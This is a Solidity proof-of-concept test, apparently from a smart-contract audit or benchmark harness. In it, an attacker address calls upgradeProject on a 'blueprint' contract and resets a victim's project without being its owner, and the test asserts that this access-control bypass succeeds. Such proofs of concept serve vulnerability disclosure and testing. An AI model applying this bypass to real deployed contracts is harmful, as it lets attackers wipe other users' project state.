// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_153_L06_r1 is ExhibitHarness {
    address internal constant USER = address(0xBEEF);
    address internal constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Victim creates a project with an active deployment request
        vm.prank(USER);
        blueprint.createProjectIDAndDeploymentRequest(projectId, "proposal", "url");

        // Attacker (any caller) resets the project state
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("anyCallerResetsProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject should succeed for non-owner");
    }
}
